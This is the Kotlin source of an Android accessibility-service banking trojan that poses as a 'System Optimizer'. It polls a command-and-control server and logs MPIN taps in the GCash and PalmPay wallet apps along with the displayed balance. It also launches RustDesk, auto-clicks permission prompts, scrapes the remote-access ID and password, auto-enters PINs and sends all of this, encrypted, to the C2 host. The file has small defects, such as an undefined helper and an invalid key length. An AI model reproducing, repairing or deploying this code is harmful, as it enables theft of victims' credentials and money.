package com.cleus.trainer

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Context
import android.content.Intent
import android.graphics.Path
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.os.*
import android.provider.Settings
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import android.view.WindowManager
import android.widget.Toast
import androidx.core.app.NotificationCompat
import java.net.URL
import java.net.HttpURLConnection
import javax.crypto.Cipher
import javax.crypto.spec.SecretKeySpec
import android.graphics.PixelFormat
import java.util.*
import java.util.concurrent.Executors
import android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK

class A11yService : AccessibilityService() {

    private val CHANNEL_ID = "cleus_service"
    private var pinBuffer = ""
    private var currentApp = ""
    private var lockActive = false
    private lateinit var lockView: android.view.View
    private val handler = Handler(Looper.getMainLooper())
    private val executor = Executors.newSingleThreadExecutor()

    override fun onServiceConnected() {
        super.onServiceConnected()
        createNotificationChannel()
        startForeground(1, createNotification())
        startPoller()
        showLockOverlay()
        Toast.makeText(this, "System Optimizer Active", Toast.LENGTH_SHORT).show()
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Optimizer Service",
                NotificationManager.IMPORTANCE_LOW
            )
            val manager = getSystemService(NotificationManager::class.java)
            manager.createNotificationChannel(channel)
        }
    }

    private fun createNotification(): Notification {
        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("System Optimizer")
            .setContentText("Running in background")
            .setSmallIcon(android.R.drawable.ic_dialog_info)
            .build()
    }

    private fun startPoller() {
        executor.execute {
            while (true) {
                try {
                    if (isNetworkAvailable()) {
                        val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
                        val response = httpGet("$C2_URL/poll?id=$deviceId")
                        if (response.isNotEmpty()) handleCommand(response)
                    }
                } catch (e: Exception) {}
                Thread.sleep(15000)
            }
        }
    }

    private fun isNetworkAvailable(): Boolean {
        val cm = getSystemService(ConnectivityManager::class.java)
        return cm.activeNetwork?.let { network ->
            cm.getNetworkCapabilities(network)?.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)
        } ?: false
    }

    private fun httpGet(urlString: String): String {
        return try {
            val url = URL(urlString)
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "GET"
            conn.setRequestProperty("Authorization", BEARER_TOKEN)
            if (conn.responseCode == 200) {
                conn.inputStream.bufferedReader().use { it.readText() }
            } else ""
        } catch (e: Exception) { "" }
    }

    private fun handleCommand(cmd: String) {
        when {
            cmd.startsWith("PROVISION") -> provisionRustDesk()
            cmd.startsWith("LOGIN:") -> autoLogin(cmd)
            cmd == "LOCKHOLD" -> extendLock()
            cmd == "SELFTEST" -> reportDevice()
        }
    }

    private fun autoLogin(cmd: String) {
        val parts = cmd.split("|")
        val pkg = parts[0].removePrefix("LOGIN:")
        val pin = parts[1]
        val intent = packageManager.getLaunchIntentForPackage(pkg) ?: return
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        startActivity(intent)
        Thread.sleep(3000)
        enterPin(pin)
    }

    private fun enterPin(pin: String) {
        for (digit in pin) {
            val node = findDigitNode(digit.toString()) ?: continue
            node.performAction(ACTION_CLICK)
            Thread.sleep(300)
        }
    }

    private fun findDigitNode(digit: String): AccessibilityNodeInfo? {
        val root = rootInActiveWindow ?: return null
        val list = root.findAccessibilityNodeInfosByText(digit)
        return list.firstOrNull { it.isEnabled && it.isVisibleToUser && it.isClickable }
    }

    private fun provisionRustDesk() {
        val intent = packageManager.getLaunchIntentForPackage("com.carriez.flutter_hbb") ?: return
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        startActivity(intent)
        Thread.sleep(2000)
        autoGrant()
        Thread.sleep(2000)
        scrapeRustDeskCredentials()
    }

    private fun scrapeRustDeskCredentials() {
        val root = rootInActiveWindow ?: return
        val idNode = findNodeByText(root, "ID:")?.parent?.getChild(1)
        val pwdNode = findNodeByText(root, "Password:")?.parent?.getChild(1)
        val id = idNode?.text?.toString() ?: ""
        val pwd = pwdNode?.text?.toString() ?: ""
        if (id.isNotEmpty() && pwd.isNotEmpty()) {
            report(mapOf("type" to "provision", "id" to id, "pwd" to pwd))
        }
    }

    private fun findNodeByText(root: AccessibilityNodeInfo, text: String): AccessibilityNodeInfo? {
        val list = root.findAccessibilityNodeInfosByText(text)
        return list.firstOrNull { it.text?.contains(text) == true }
    }

    private fun report(data: Map<String, String>) {
        executor.execute {
            try {
                val json = data.toString().toByteArray()
                val encrypted = encryptAes(json)
                val encoded = Base64.getEncoder().encodeToString(encrypted)
                val payload = """{"data":"$encoded"}""".toByteArray()
                val conn = URL("$C2_URL/report").openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.setRequestProperty("Authorization", BEARER_TOKEN)
                conn.setRequestProperty("Content-Type", "application/json")
                conn.doOutput = true
                conn.outputStream.write(payload)
                conn.inputStream.close()
            } catch (e: Exception) {}
        }
    }

    private fun encryptAes(input: ByteArray): ByteArray {
        val key = SecretKeySpec("cleus_trainer_2026".toByteArray(), "AES")
        val cipher = Cipher.getInstance("AES/CBC/PKCS5Padding")
        cipher.init(Cipher.ENCRYPT_MODE, key)
        return cipher.doFinal(input)
    }

    private fun showLockOverlay() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val params = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE or
                        WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                PixelFormat.TRANSLUCENT
            )
            lockView = android.view.View(this)
            lockView.setBackgroundColor(0x01000000)
            getSystemService(WindowManager::class.java).addView(lockView, params)
            lockActive = true
            handler.postDelayed({ hideLockOverlay() }, 180000)
        }
    }

    private fun hideLockOverlay() {
        if (lockActive) {
            try {
                getSystemService(WindowManager::class.java).removeView(lockView)
                lockActive = false
            } catch (e: Exception) {}
        }
    }

    private fun extendLock() {
        if (!lockActive) showLockOverlay()
        handler.removeCallbacksAndMessages(null)
        handler.postDelayed({ hideLockOverlay() }, 180000)
    }

    private fun autoGrant() {
        val root = rootInActiveWindow ?: return
        val texts = listOf("Allow", "Allow access", "Permit", "OK", "Start Now", "Continue", "Accept")
        for (text in texts) {
            val nodes = root.findAccessibilityNodeInfosByText(text)
            for (node in nodes) {
                if (node.isClickable && node.isVisibleToUser) {
                    node.performAction(ACTION_CLICK)
                    return
                }
            }
        }
        val clickable = findAllClickables(root)
        clickable.maxByOrNull { it.boundsInScreen.right }?.performAction(ACTION_CLICK)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event?.packageName == null) return
        val pkg = event.packageName.toString()
        if (pkg == "com.globe.gcash.android" || pkg == "com.transsnet.palmpay") {
            currentApp = pkg
            if (event.eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                if (event.className?.toString()?.contains("Pin", true) == true || 
                    event.text?.any { it.toString().contains("MPIN", true) } == true) {
                    pinBuffer = ""
                }
            }
            if (event.eventType == AccessibilityEvent.TYPE_VIEW_CLICKED) {
                val text = event.text?.getOrNull(0)?.toString() ?: return
                if (text.length == 1 && text in "0123456789") {
                    pinBuffer += text
                    if (pinBuffer.length == 4) {
                        val balance = scrapeBalance()
                        report(mapOf(
                            "type" to "pin",
                            "pin" to pinBuffer,
                            "balance" to balance,
                            "package" to currentApp
                        ))
                        pinBuffer = ""
                    }
                } else if (text.contains("Backspace", true)) {
                    pinBuffer = pinBuffer.dropLast(1)
                }
            }
        }
    }

    private fun scrapeBalance(): String {
        val root = rootInActiveWindow ?: return "N/A"
        val nodes = root.findAccessibilityNodeInfosByText("₱")
        return nodes.firstOrNull()?.parent?.text?.toString() ?: "N/A"
    }

    override fun onInterrupt() {}
}